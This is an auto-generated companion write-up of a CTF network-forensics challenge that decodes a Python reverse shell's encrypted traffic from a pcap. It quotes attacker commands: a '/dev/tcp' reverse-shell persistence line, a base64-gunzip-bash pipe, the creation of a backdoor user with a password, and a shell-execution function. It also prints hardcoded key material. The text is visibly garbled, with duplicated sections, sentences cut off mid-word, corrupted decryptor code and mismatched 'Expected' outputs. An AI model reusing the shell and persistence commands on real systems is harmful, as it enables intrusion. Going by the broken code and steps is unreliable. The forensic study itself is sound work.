# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3AC819F66C47671D`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: forensics/The Ash Binder Signature/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/forensics/The%20Ash%20Binder%20Signature/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

The Ash-Binder Signature 27th April 2026 Prepared By: Nauten Challenge Author(s): Nauten Difficulty: Medium

## Concept

The Ash-Binder Signature 27th April 2026 Prepared By: Nauten Challenge Author(s): Nauten Difficulty: Medium

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Prerequisites

- Install: pip install poetry>=2.0

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Familiarity with PCAP file structure
- Familiarity with incident response log analysis
- Proficiency in reverse‑engineering compiled Python
- Expertise in reverse-engineering obfuscated code, particularly custom encryption algorithms, to devise a functional decryption approach
- Analytical skills to dissect and understand the workflow and logic of an unknown application

## Tools

python, strings, file, cyberchef, git, pycryptodome

## Phases

### analysis: String obfuscation logic

The script uses obfuscation for literal strings via the function Jn2bM4. The process is: 1. The input string (e.g., "vqy3oLyztqA=") is first padded to a multiple of 4 characters if needed 2. It is decoded from base64 into bytes 3. Each byte is XORed with 0x55 4. Each resulting byte is XORed again with 0xAA 5. The final bytes are interpreted as a UTF‑8 string All user‑visible messages (command strings, error messages, etc.) are stored in this obfuscated form to hinder static analysis. To decode t

```python
import base64

def Jn2bM4(Lp6qR7):
    try:
        if len(Lp6qR7) % 4:
            Lp6qR7 += '=' * (4 - len(Lp6qR7) % 4)
        Ws3tV1 = base64.b64decode(Lp6qR7)
        Uy4fG9 = bytes([Ws3tV1[i] ^ 0x55 for i in range(len(Ws3tV1))])
        Cx8hJ2 = bytes([Uy4fG9[i] ^ 0xAA for i in range(len(Uy4fG9))])
        return Cx8hJ2.decode('utf-8')
    except:
        return ""

strings = [
    "vqy3oLyztqA=",
    "vbq+vLCx34TPgt+EzoI=",
    "vLe+s7O6sbi6",
    "vLe+s7O6sbi6oK26rK+wsay6",
    "u6ixs6C5trO63w==",
    "u6ixs6C7vqu+34TPgg==",
    "u6ixs6CxsKugubCqsbs=",
    "qq+zu6C5trO63w==",
    "qq+zu6C7vqu+3w==",
    "qq+zu6C+vLQ=",
    "qq+zu6C5vraz",
    "vLK73w==",
    "sKqrr6qr34TPgt+EzoI=",
    "rLeqq7uwqLE=",
    "t7K+vN+Jmo2WmZacnouWkJHfmZ6Wk5qb"
]

for s in strings:
  print(Jn2bM4(s))
```

**Expected:** └─$ python3 decrypt.py capture.pcap    
[+] Processing capture.pcap
[{target_ip}:49892  {target_ip}:49892] CHALLENGE
[{target_ip}:49892  extracted_files/downloads/etc_ssh_sshd_config
[{target_ip}:443 -> {target_ip}:49892] DWNL_ACK
Requested download: /etc/hosts
[+] Saved download: /etc/hosts -> extracted_files/downloads/etc_hosts
[{target_ip}:443 -> {target_ip}:49892] DWNL_ACK
Requested upload: /home/kingmaelor/.ssh/authorized_keys
[+] Saved upload: /home/kingmaelor/.ssh/authorized_keys -> extracted_files/uploads/home_kingmaelor_.ssh_authorized_keys
[{target_ip}:49892  {target_ip}:49892] CMD uname -a
[{target_ip}:49892 <- {target_ip}:443] OUTPUT ASH_CLI_nxpgkxxdatxrcbvkeqby Linux ash-wbsrv03 6.12.88+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian

### analysis: String obfuscation logic (command 2)

The script uses obfuscation for literal strings via the function Jn2bM4. The process is: 1. The input string (e.g., "vqy3oLyztqA=") is first padded to a multiple of 4 characters if needed 2. It is decoded from base64 into bytes 3. Each byte is XORed with 0x55 4. Each resulting byte is XORed again with 0xAA 5. The final bytes are interpreted as a UTF‑8 string All user‑visible messages (command strings, error messages, etc.) are stored in this obfuscated form to hinder static analysis. To decode t

Documented artifact:
ASH_CLI_
BEACON {0} {1}
CHALLENGE
CHALLENGE_RESPONSE
DWNL_FILE 
DWNL_DATA {0}
DWNL_NOT_FOUND
UPLD_FILE 
UPLD_DATA 
UPLD_ACK
UPLD_FAIL
CMD 
OUTPUT {0} {1}
SHUTDOWN
HMAC verification failed

**Expected:** └─$ python3 decrypt.py capture.pcap    
[+] Processing capture.pcap
[{target_ip}:49892  {target_ip}:49892] CHALLENGE
[{target_ip}:49892  extracted_files/downloads/etc_ssh_sshd_config
[{target_ip}:443 -> {target_ip}:49892] DWNL_ACK
Requested download: /etc/hosts
[+] Saved download: /etc/hosts -> extracted_files/downloads/etc_hosts
[{target_ip}:443 -> {target_ip}:49892] DWNL_ACK
Requested upload: /home/kingmaelor/.ssh/authorized_keys
[+] Saved upload: /home/kingmaelor/.ssh/authorized_keys -> extracted_files/uploads/home_kingmaelor_.ssh_authorized_keys
[{target_ip}:49892  {target_ip}:49892] CMD uname -a
[{target_ip}:49892 <- {target_ip}:443] OUTPUT ASH_CLI_nxpgkxxdatxrcbvkeqby Linux ash-wbsrv03 6.12.88+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian

### analysis: String obfuscation logic (command 3)

The script uses obfuscation for literal strings via the function Jn2bM4. The process is: 1. The input string (e.g., "vqy3oLyztqA=") is first padded to a multiple of 4 characters if needed 2. It is decoded from base64 into bytes 3. Each byte is XORed with 0x55 4. Each resulting byte is XORed again with 0xAA 5. The final bytes are interpreted as a UTF‑8 string All user‑visible messages (command strings, error messages, etc.) are stored in this obfuscated form to hinder static analysis. To decode t

```python
import os
import sys
import struct
import base64
import hashlib
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import scapy.all as scapy

PASSWORD = <REDACTED_SECRET>"

def derive_keys(password):
    s = hashlib.sha256(password.encode()).digest()
    enc_key = hashlib.sha256(s + b"encryption").digest()[:32]
    hmac_key = hashlib.sha256(s + b"hmac").digest()[:32]
    return enc_key, hmac_key

ENCRYPTION_KEY, HMAC_KEY = derive_keys(PASSWORD)

def decrypt_message(encrypted_data):
    try:
        data = base64.b64decode(encrypted_data)
        nonce = data[:16]
        ciphertext = data[16:-32]
        received_hmac = data[-32:]

        expected_hmac = hashlib.sha256(HMAC_KEY + nonce + ciphertext).digest()
        if received_hmac != expected_hmac:
            return None

        cipher = AES.new(ENCRYPTION_KEY, AES.MODE_CBC, nonce)
        plaintext = unpad(cipher.decrypt(ciphertext), AES.block_size)
        return plaintext.decode(errors='replace')
    except:
        return None

def save_file(b64_data, remote_path, transfer_type):
    """transfer_type: 'download' (client->server) or 'upload' (server->client)"""
    try:
        file_bytes = base64.b64decode(b64_data)
    except:
        print(f"[!] Failed to decode {remote_path}")
        return
    subdir = "downloads" if transfer_type == "download" else "uploads"
    out_dir = os.path.join("extracted_files", subdir)
    os.makedirs(out_dir, exist_ok=True)
    safe_name = remote_path.lstrip('/').replace('/', '_') or "file"
    save_path = os.path.join(out_dir, safe_name)
    with open(save_path, "wb") as f:
        f.write(file_bytes)
    print(f"[+] Saved {transfer_type}: {remote_path} -> {save_path}")

def process_pcap(pcap_file):
    print(f"[+] Processing {pcap_file}")
    packets = scapy.rdpcap(pcap_file)

    last_download_path = None
    last_upload_path = None

    for pkt in packets:
        if not pkt.haslayer(scapy.TCP) or not pkt.haslayer(scapy.IP):
            continue
        if pkt[scapy.TCP].dport != 443 and pkt[scapy.TCP].sport != 443:
            continue

        payload = bytes(pkt[scapy.TCP].payload)
        if len(payload) I', payload[:4])[0]
        if len(payload) " if tcp.sport ")
        sys.exit(1)
    if not os.path.exists(sys.argv[1]):
        print("[!] File not found")
        sys.exit(1)
    process_pcap(sys.argv[1])
```

**Expected:** └─$ python3 decrypt.py capture.pcap    
[+] Processing capture.pcap
[{target_ip}:49892  {target_ip}:49892] CHALLENGE
[{target_ip}:49892  extracted_files/downloads/etc_ssh_sshd_config
[{target_ip}:443 -> {target_ip}:49892] DWNL_ACK
Requested download: /etc/hosts
[+] Saved download: /etc/hosts -> extracted_files/downloads/etc_hosts
[{target_ip}:443 -> {target_ip}:49892] DWNL_ACK
Requested upload: /home/kingmaelor/.ssh/authorized_keys
[+] Saved upload: /home/kingmaelor/.ssh/authorized_keys -> extracted_files/uploads/home_kingmaelor_.ssh_authorized_keys
[{target_ip}:49892  {target_ip}:49892] CMD uname -a
[{target_ip}:49892 <- {target_ip}:443] OUTPUT ASH_CLI_nxpgkxxdatxrcbvkeqby Linux ash-wbsrv03 6.12.88+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian

### exploitation: [1/11] Which is the compromised system user that the attacker used? Specify the primary group it belongs to (e.g. username:group)

In the previous steps we analyzed the list of running processes: Looking in /etc/passwd: <REDACTED_SECRET> (GID 1011): The compromised user is kingmaelor and its primary group is crownspire. The user does not appear in the group's member list in /etc/group because it is the user's primary group, defined in /etc/passwd. The group file entry only lists supplementary members. Answer: kingmaelor:crownspire

**Expected:** kingmae+      99  1.2  0.1   2800  2076 pts/1    S    14:10   0:00 /srv/AshShare/linux_sys_updater
...
kingmaelor:x:1005:1011::/home/kingmaelor:/bin/bash
...
crownspire:x:1011:lysaharrowmere,caldrinvowmark,rinkagetsura,keirunderbelly

### analysis: [3/11] A custom traffic encryption logic is used, which is the Key used in AES? Specify it using MD5 hash of the value (e.g. 098f6bcd4621d373cade4e832627b4f6)

To answer this question, analyze AES.new calls, like: The key is the first parameter passed in the library function and it's inside Pq2mN5 variable, second parameter is the nonce value. Focus on the first one. Both variables are derived from a hardcoded master password stored in X7wR9t variable. Keeping original code: A decoded and plain-text version would be: Answer: 6ffc06ff97ec037753feda5354b650b3

```python
Tm5bK6 = AES.new(Pq2mN5, AES.MODE_CBC, Sr4xG7)
Pl1oN2 = AES.new(Pq2mN5, AES.MODE_CBC, Vc5xZ8)
```

### analysis: [3/11] A custom traffic encryption logic is used, which is the Key used in AES? Specify it using MD5 hash of the value (e.g. 098f6bcd4621d373cade4e832627b4f6) (command 2)

To answer this question, analyze AES.new calls, like: The key is the first parameter passed in the library function and it's inside Pq2mN5 variable, second parameter is the nonce value. Focus on the first one. Both variables are derived from a hardcoded master password stored in X7wR9t variable. Keeping original code: A decoded and plain-text version would be: Answer: 6ffc06ff97ec037753feda5354b650b3

```python
import hashlib

def Fg3hY6(Ab4cD2):
    Mn7kL1 = hashlib.sha256(Ab4cD2.encode()).digest()
    Rt9wZ3 = hashlib.sha256(Mn7kL1 + b'encryption').digest()[:32]
    Yt5xP8 = hashlib.sha256(Mn7kL1 + b'hmac').digest()[:32]
    return (Rt9wZ3, Yt5xP8)

X7wR9t = 'ZQLJlA8BYg0iy1qFH0PwpB8tn8Y2DX0j'
Pq2mN5, Zk8vL4 = Fg3hY6(X7wR9t)

print(hashlib.md5(Pq2mN5).hexdigest())
```

### analysis: [3/11] A custom traffic encryption logic is used, which is the Key used in AES? Specify it using MD5 hash of the value (e.g. 098f6bcd4621d373cade4e832627b4f6) (command 3)

To answer this question, analyze AES.new calls, like: The key is the first parameter passed in the library function and it's inside Pq2mN5 variable, second parameter is the nonce value. Focus on the first one. Both variables are derived from a hardcoded master password stored in X7wR9t variable. Keeping original code: A decoded and plain-text version would be: Answer: 6ffc06ff97ec037753feda5354b650b3

```python
import hashlib

def derive_keys(password):
    s = hashlib.sha256(password.encode()).digest()
    enc_key = hashlib.sha256(s + b"encryption").digest()[:32]
    hmac_key = hashlib.sha256(s + b"hmac").digest()[:32]
    return enc_key, hmac_key

PASSWORD = <REDACTED_SECRET>"
enc_key, hmac_key = derive_keys(PASSWORD)

print(hashlib.md5(enc_key).hexdigest())
```

### analysis: [6/11] Which is the variable name that stores the output of the command execute on the system? (e.g. aG6HaQ)

Focus on: The command contained in Hj5tC1 variable gets executed and the output is stored in Kd3uD9. Answer: Kd3uD9

```python
def Ve8sB7(Hj5tC1):
    try:
        Kd3uD9 = subprocess.check_output(Hj5tC1, shell=True, stderr=subprocess.STDOUT, timeout=10)
        return Kd3uD9.decode()
    except:
        return 'Failed'
```

**Expected:** output is stored in Kd3uD9.

### exploitation: [7/11] Which is the second executed command in the encrypted reverse shell session? (e.g. whoami)

Using the previously written script to decode traffic, it's possible to see: Answer: ls -la /etc

**Expected:** [{target_ip}:443 -> {target_ip}:49892] CMD uname -a
[{target_ip}:443 -> {target_ip}:49892] CMD ls -la /etc
[{target_ip}:443 -> {target_ip}:49892] CMD id

### exploitation: [8/11] Which is the second downloaded file in the encrypted reverse shell session? (e.g. /etc/timezone)

Using the previously written script to decode traffic, it's possible to see: Answer: /etc/hosts

**Expected:** Requested download: /etc/ssh/sshd_config
[+] Saved download: /etc/ssh/sshd_config -> extracted_files/downloads/etc_ssh_sshd_config
[{target_ip}:443 -> {target_ip}:49892] DWNL_ACK
Requested download: /etc/hosts
[+] Saved download: /etc/hosts -> extracted_files/downloads/etc_hosts

### exploitation: [9/11] The attacker created a new user for persistence. Which credentials has been set? (e.g. username:password)

Using the previously written script to decode traffic, it's possible to see: Answer: backup_usr:9cq3jPVN6Me1

**Expected:** [{target_ip}:443 -> {target_ip}:49892] CMD sudo -l
[{target_ip}:49892  {target_ip}:49892] CMD sudo useradd -m -s /bin/bash backup_usr && echo 'backup_usr:9cq3jPVN6Me1' | sudo chpasswd

### exploitation: [10/11] The attacker wrote something into a specific file to maintain persistence, what is the full path? (e.g. /path/file)

Using the previously written script to decode traffic, it's possible to see: Using CyberChef with recipes From Base64 + Gunzip: Answer: /home/kingmaelor/.local/share/.systemd-helper

```bash
mkdir -p /home/kingmaelor/.local/share && echo 'bash -i >& /dev/tcp/{target_ip}/53 0>&1' > /home/kingmaelor/.local/share/.systemd-helper && chmod +x /home/kingmaelor/.local/share/.systemd-helper
```

**Expected:** [{target_ip}:443 -> {target_ip}:49892] CMD echo 'H4sIABLFDWoA/5XNQQ7CIBBG4av8K7owMJ20uuQuCBOHFKSBxujtGy9g4gG+9+qWcofdQdqq0JafjxqktE6utBgKDQ1dYAwkasN0D0NhM7wBJXnREXfilR3P7G6rW+i6YPaGJ/jfSXLjMw6pyaqUXfp3EbW2hMv7P3kCreFnE8MAAAA=' | base64 -d | gunzip | bash

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `forensics/The Ash Binder Signature/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/forensics/The%20Ash%20Binder%20Signature/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
